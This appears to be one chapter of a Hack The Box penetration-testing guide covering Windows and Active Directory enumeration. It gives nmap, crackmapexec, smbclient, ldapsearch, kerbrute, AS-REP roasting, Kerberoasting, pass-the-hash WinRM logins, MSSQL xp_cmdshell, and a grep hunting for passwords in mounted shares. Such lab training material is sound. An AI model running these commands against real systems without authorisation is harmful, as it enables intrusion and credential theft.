[◀ Prev: Windows HTB Methodology Framework](02-methodology-framework.md) · [🏠 Index](README.md) · [Next: SMB & Active Directory Attacks ▶](04-smb-and-ad-attacks.md)

---

# 03 · Windows Enumeration

## 3.1 Port Scanning — Windows Service Awareness

```bash
# Phase 1 — Fast full port scan
sudo nmap -p- --min-rate 5000 -T4 $TARGET -oA nmap/allports
PORTS=$(grep '/tcp.*open' nmap/allports.nmap | awk -F/ '{printf "%s,",$1}' | sed
's/,$//')
echo "Open ports: $PORTS"

# Phase 2 — Detailed service and version scan
sudo nmap -sV -sC -p$PORTS $TARGET -oA nmap/detailed

# Phase 3 — Windows-specific scripts
sudo nmap --script='smb-vuln-ms17-010,smb-vuln-ms08-067,smb-security-mode,smb2-
security-mode,smb-enum-shares,smb-enum-users' -p 445 $TARGET -oA nmap/smb

# UDP scan — DNS and SNMP common on Windows DCs
sudo nmap -sU --top-ports 20 $TARGET -oA nmap/udp
sudo nmap -sU -p 53,161,123,500 $TARGET
```

## 3.2 Key Windows Port Reference

| Port | Service | Attack Relevance |
| --- | --- | --- |
| 53 TCP/UDP | DNS | Zone transfer, hostname discovery, domain name |
| 88 TCP/UDP | Kerberos | DC present — Kerberoasting, AS-REP, ticket requests |
| 135 TCP | RPC Endpoint Map | WMI, DCOM enumeration, null session |
| 139 TCP | NetBIOS Session | SMB over NetBIOS, legacy share access |
| 389 TCP | LDAP | User/group/computer enumeration, anonymous bind |
| 445 TCP | SMB | Share enum, null session, PTH, code execution |
| 464 TCP | Kpasswd | Kerberos password change |
| 636 TCP | LDAPS | Encrypted LDAP — same attacks over TLS |
| 593 TCP | RPC over HTTP | Exchange, RPC tunneling |
| 1433 TCP | MSSQL | SA login, xp_cmdshell RCE, linked server abuse |
| 3268 TCP | Global Catalog | Domain-wide LDAP — useful for AD enumeration |
| 3389 TCP | RDP | Remote desktop, PTH with restricted admin mode |
| 5985 TCP | WinRM HTTP | PowerShell remoting — evil-winrm if creds known |
| 5986 TCP | WinRM HTTPS | Encrypted WinRM — TLS certificate required |
| 8080/8443 | HTTP Alt | Custom web apps, Jenkins, Tomcat, IIS alt |
| 47001 TCP | WinRM Alt | Alternative WinRM port |

## 3.3 SMB Enumeration — Complete Reference

### Null Session and Initial Enumeration

```bash
# crackmapexec — Swiss army knife for Windows
crackmapexec smb $TARGET
crackmapexec smb $TARGET --shares -u '' -p ''
crackmapexec smb $TARGET --shares -u 'guest' -p ''
crackmapexec smb $TARGET --users -u '' -p ''
crackmapexec smb $TARGET --pass-pol -u '' -p ''

# enum4linux-ng — comprehensive enumeration
enum4linux-ng -A $TARGET
enum4linux-ng -A $TARGET -u '' -p ''

# smbclient — manual share access
smbclient -L //$TARGET -N
smbclient //$TARGET/ShareName -N
smbclient //$TARGET/C$ -U 'Administrator%password'

# smbmap — map all accessible shares
smbmap -H $TARGET
smbmap -H $TARGET -u '' -p ''
smbmap -H $TARGET -u user -p pass -r ShareName

# rpcclient — RPC enumeration
rpcclient -U '' -N $TARGET

rpcclient -U 'user%pass' $TARGET
# Inside rpcclient:
# enumdomusers       -> all domain users
# enumdomgroups      -> all domain groups
# querydispinfo      -> user details with RIDs
# getdompwinfo       -> password policy
# queryuser <RID>    -> specific user details
# enumalsgroups domain -> builtin group listing
```

### RID Cycling — Enumerate All Users

```bash
# RID cycling finds all users even without enumdomusers permission
crackmapexec smb $TARGET -u '' -p '' --rid-brute
crackmapexec smb $TARGET -u 'guest' -p '' --rid-brute

# impacket lookupsid
impacket-lookupsid anonymous@$TARGET -no-pass
impacket-lookupsid 'DOMAIN/user:pass'@$TARGET

# Extract just usernames from output
impacket-lookupsid anonymous@$TARGET -no-pass | grep SidTypeUser | awk '{print $2}' |
cut -d'\\' -f2
```

### SMB Share Deep Dive

```bash
# Recursively list share contents
smbclient //$TARGET/ShareName -N -c 'recurse ON; ls'
smbmap -H $TARGET -u '' --download 'ShareName/interesting_file.txt'

# Mount SMB share on Kali
sudo mkdir -p /mnt/smb
sudo mount -t cifs //$TARGET/ShareName /mnt/smb -o username=user,password=pass
sudo mount -t cifs //$TARGET/ShareName /mnt/smb -o guest,rw

# Download entire share recursively
smbget -R smb://$TARGET/ShareName -U user%pass

# Check for interesting files
find /mnt/smb -type f -name '*.txt' -o -name '*.xml' -o -name '*.conf' -o -name '*.bat'
-o -name '*.ps1' 2>/dev/null
grep -r 'password\|passwd\|creds\|secret' /mnt/smb/ 2>/dev/null
```

## 3.4 LDAP Enumeration — Active Directory

```bash
# Anonymous LDAP bind — check if allowed
ldapsearch -x -H ldap://$TARGET -b '' -s base namingContexts
ldapsearch -x -H ldap://$TARGET -b 'dc=domain,dc=local'

# Enumerate users anonymously
ldapsearch -x -H ldap://$TARGET -b 'dc=domain,dc=local' '(objectClass=user)' cn
sAMAccountName

# Authenticated LDAP enumeration
ldapsearch -x -H ldap://$TARGET -D 'user@domain.local' -w 'password' \
  -b 'dc=domain,dc=local' '(objectClass=user)' \
  cn sAMAccountName memberOf description

# Check for password in description field (common HTB find)
ldapsearch -x -H ldap://$TARGET -D 'user@domain.local' -w 'password' \
  -b 'dc=domain,dc=local' '(objectClass=user)' description | grep -i description

# windapsearch — wrapper for common LDAP queries
windapsearch -d domain.local -u user -p pass --users --groups --computers --privileged-
users

# ldapdomaindump — structured output
ldapdomaindump -u 'domain.local\user' -p 'pass' $TARGET -o ldap/
ls ldap/domain_*.grep   # Contains all users, groups, computers, policies
```

## 3.5 Kerberos Enumeration

```bash
# User enumeration via Kerberos (no credentials needed)
kerbrute userenum --dc $TARGET -d domain.local /usr/share/seclists/Usernames/xato-net-
10-million-usernames.txt
kerbrute userenum --dc $TARGET -d domain.local users.txt

# Build username list from SMB/LDAP/RID enumeration
# Common format combinations to try:
# firstname.lastname, f.lastname, flastname, firstname, DOMAIN\username

# AS-REP Roasting without credentials
impacket-GetNPUsers domain.local/ -dc-ip $TARGET -no-pass -usersfile users.txt
impacket-GetNPUsers domain.local/ -dc-ip $TARGET -no-pass -usersfile users.txt -
outputfile kerberos/asrep.hash

# Kerberoasting with credentials
impacket-GetUserSPNs domain.local/user:pass -dc-ip $TARGET -request
impacket-GetUserSPNs domain.local/user:pass -dc-ip $TARGET -request -outputfile
kerberos/kerb.hash
```

## 3.6 WinRM Enumeration

```bash
# Check WinRM accessibility
crackmapexec winrm $TARGET
curl -s http://$TARGET:5985/wsman 2>/dev/null | head -5

# Test credentials via WinRM
crackmapexec winrm $TARGET -u user -p pass
crackmapexec winrm $TARGET -u user -H NTLM_HASH

# Connect with evil-winrm
evil-winrm -i $TARGET -u user -p pass
evil-winrm -i $TARGET -u user -H NTLM_HASH
evil-winrm -i $TARGET -u Administrator -p pass -S              # HTTPS (5986)
```

## 3.7 MSSQL Enumeration

```bash
# Discover MSSQL instance
nmap --script=ms-sql-info,ms-sql-empty-password $TARGET -p 1433

# Connect with impacket
impacket-mssqlclient domain.local/sa@$TARGET -windows-auth
impacket-mssqlclient sa@$TARGET

# crackmapexec MSSQL
crackmapexec mssql $TARGET -u sa -p ''
crackmapexec mssql $TARGET -u sa -p pass -q 'SELECT @@version'

# Inside MSSQL shell:
# SELECT @@version;
# SELECT name FROM sys.databases;
# EXEC sp_databases;
# enable_xp_cmdshell (impacket helper)
# xp_cmdshell whoami
# xp_cmdshell 'powershell -c ...'
```

## 3.8 DNS Enumeration

```bash
# Zone transfer attempt
dig axfr domain.local @$TARGET
dnsrecon -d domain.local -t axfr -n $TARGET

# DNS brute force for subdomains
dnsrecon -d domain.local -t brt -D /usr/share/seclists/Discovery/DNS/subdomains-
top1million-5000.txt -n $TARGET

# dnsenum
dnsenum --server $TARGET domain.local

# Manual DNS queries
nslookup -type=srv _kerberos._tcp.domain.local $TARGET
nslookup -type=any domain.local $TARGET
host -l domain.local $TARGET
```

---

[◀ Prev: Windows HTB Methodology Framework](02-methodology-framework.md) · [🏠 Index](README.md) · [Next: SMB & Active Directory Attacks ▶](04-smb-and-ad-attacks.md)
